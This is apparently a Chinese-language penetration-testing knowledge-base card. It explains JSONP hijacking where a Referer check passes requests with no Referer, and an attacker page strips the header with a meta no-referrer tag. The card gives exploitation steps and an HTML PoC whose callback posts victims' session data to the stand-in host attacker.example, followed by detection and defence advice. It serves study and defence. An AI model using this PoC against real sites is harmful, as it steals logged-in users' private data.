---
id: web-generic-jsonp-referer-check-meta-no-referrer-bypass
title: JSONP 劫持遇 Referer 校验：攻击页 meta referrer=no-referrer 丢弃 Referer 后跨域读取会话数据
type: scenario
domain: web
path: web/generic
technique: jsonp-hijack-referer-presence-meta-no-referrer
tags:
- jsonp
- hijacking
- cross-origin
- referer
- referrer-policy
- meta
- sensitive-data
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1270
  verified_at: '2026-12-14T20:16:54+08:00'
  notes: 已对照原文与图01-02核对：钱包余额接口直接返回 JSON、追加 callback=call_me 后返回 /**/call_me({...}) 确认 JSONP 可用；服务端 Referer 含跨域信息即拒绝、缺失放行，攻击页 head 加 meta referrer=no-referrer 去掉 Referer 的绕过描述与原文一致。原文未附绕过成功截图，confidence=medium 合理；PoC 中 encodeURIComponent 为对原文外带代码的规范化，未改变链路。未设受影响版本。与 CSRF meta-referrer 卡、JSONP 主卡为互补关系，非重复。
url: /docs/web/generic/web-generic-jsonp-referer-check-meta-no-referrer-bypass/
draft: false
kb_aliases:
- JSONP 绕过 Referer 检查
- meta referrer no-referrer JSONP
- 去 Referer 跨域读数据
- callback 劫持 Referer 绕过
- 钱包余额 JSONP 泄露
---

## 一句话结论

JSONP 端点返回会话绑定的敏感数据（如钱包余额）且服务端校验 Referer、拒绝跨域来源，但校验逻辑把“Referer 缺失”当作放行；攻击页在 `<head>` 加入 `<meta name="referrer" content="no-referrer">` 后，浏览器加载 `<script src>` 时不再发送 Referer，请求即通过校验，回调函数在攻击者页面执行并读出数据外带。

## 原理

- JSONP 端点把 `callback` 参数原样拼进响应（如 `/**/call_me({...})`），`<script src>` 跨域加载时不受同源策略限制，响应脚本在引用页面（攻击者页面）上下文执行，攻击者定义同名回调即可拿到数据。
- 服务端的 Referer 校验常见缺陷是“存在才校验”：Referer 含跨域信息时拒绝，但 Referer 为空时直接放行（或白名单判断被短路）。Referer 是可选请求头，攻击者可以主动让浏览器不发。
- 页面的 referrer 策略作用于该页面发起的所有子资源请求；`<meta name="referrer" content="no-referrer">` 使脚本请求不带 Referer（等价响应头 `Referrer-Policy: no-referrer`），于是“缺失即放行”的校验被绕过。
- 为什么成立：校验器把“缺失 Referer”视为可信，而缺失恰恰是攻击者可控制的；JSONP 又让跨域响应在攻击者上下文执行，两者叠加即可在受害者登录态下读取数据。
- 边界：若服务端对缺失 Referer 也拒绝、校验 Origin、回调名白名单、`X-Content-Type-Options: nosniff` 或 Cookie `SameSite=Lax/Strict` 不随跨站子资源发送，则链断。

## 触发条件

- 目标存在接受 `callback` 参数并返回会话敏感数据的 JSONP 端点；
- 端点做 Referer 校验，但“Referer 缺失”被放行（或只拒绝含跨域信息的 Referer）；
- 受害者已在目标站登录，且会话 Cookie 能随跨站 script 请求发送（`SameSite=None` 或旧浏览器）；
- 攻击者可托管页面并投递给受害者，且有接收外带数据的服务器。

## 利用步骤

1. 确认 JSONP：请求 `https://target/api?callback=call_me`，响应形如 `/**/call_me({"status":0,"data":{...}})` 即支持 JSONP。
2. 确认 Referer 校验：在本地 `file://` 页面或直接请求可拿到数据；把攻击页部署到 Web 服务器后跨域加载返回鉴权错误/跳转登录页，说明服务端检查 Referer。
3. 在攻击页 `<head>` 加入 `<meta name="referrer" content="no-referrer">`，使 script 请求不带 Referer。
4. 回调函数中把响应对象序列化后 POST 到攻击者服务器。
5. 把页面链接发给受害者；受害浏览器带会话请求 JSONP 端点，攻击者服务器收到数据。

## PoC

```html
<html>
<head><meta name="referrer" content="no-referrer"></head>
<body>
<script>
function call_me(response) {
  var http = new XMLHttpRequest();
  var url = 'https://attacker.example/store.php';
  var params = 'data=' + encodeURIComponent(JSON.stringify(response));
  http.open('POST', url, true);
  http.setRequestHeader('Content-type', 'application/x-www-form-urlencoded');
  http.send(params);
}
</script>
<script src="https://target.example/payment/wallet/balance?callback=call_me"></script>
</body>
</html>
```

原文截图：直接访问钱包余额接口返回 JSON；追加 `?callback=call_me` 后返回 `/**/call_me({...})`，确认 JSONP 可用。原文称加 meta 后跨域部署也能取到数据（未附成功截图）。

## 变体与关联

- [[web-generic-jsonp-hijack-script-credential-read-token-theft]]：JSONP 劫持主卡（端点无来源校验时的基础利用）。
- [[web-generic-csrf-referer-header-presence-meta-referrer]]：同一“缺失 Referer 即放行”缺陷在 CSRF 表单场景的绕过。
- [[pentest-recon-jsonp-sensitive-endpoint-automated-discovery]]：JSONP 端点发现与去 Referer 重放验证。
- 变体：用响应头 `Referrer-Policy: no-referrer`、`<a rel="noreferrer">`、`data:` URI 页面或 https→http 降级丢弃 Referer；若服务端校验 Referer 前缀/包含，可配合子域名后缀绕过。
- 边界：缺失 Referer 被拒绝、严格 Origin 校验、SameSite Cookie、一次性 token 时失效。

## 检测与防御

- 检测：JSONP 端点出现来自外部页面的 script 请求且无 Referer；同一接口被大量无 Referer 请求读取会话数据；响应中出现 `callback(` 且携带敏感字段。
- 防御：Referer/Origin 校验采用默认拒绝（缺失即拒绝）并解析 URL 比较 host；JSONP 不回传敏感数据，改用 Origin 白名单的 CORS；callback 名白名单；Cookie 设置 `SameSite=Lax/Strict` 与 `HttpOnly`。
